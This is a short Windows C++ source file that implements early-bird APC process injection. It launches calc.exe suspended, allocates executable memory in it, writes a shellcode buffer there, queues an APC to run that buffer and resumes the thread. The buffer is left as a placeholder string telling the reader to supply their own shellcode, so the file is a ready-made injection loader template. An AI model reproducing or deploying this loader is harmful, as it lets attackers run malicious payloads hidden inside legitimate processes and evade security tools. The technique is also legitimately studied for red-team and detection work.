


#include <iostream>
#include <Windows.h>
#include <cstdio>
#include <processthreadsapi.h>


int main() {

	unsigned char buf[] ="Find your own shellcode!";

	STARTUPINFOA si = { 0 };
	PROCESS_INFORMATION pi = { 0 };
	SIZE_T shellsize = sizeof(buf);

	CreateProcessA("C:\\Windows\\System32\\calc.exe", NULL, NULL,NULL, FALSE, CREATE_SUSPENDED, NULL,NULL, &si, &pi  );
	
	HANDLE victimprocess = pi.hProcess;
	HANDLE handlethread = pi.hThread;

	LPVOID shellAddress = VirtualAllocEx(victimprocess, NULL, shellsize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);

	PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)shellAddress;

	WriteProcessMemory(victimprocess, shellAddress, buf, shellsize, NULL);
	QueueUserAPC((PAPCFUNC)apcRoutine, handlethread, NULL);
	Sleep(10000);
	ResumeThread(handlethread);
	
	return 0;
}
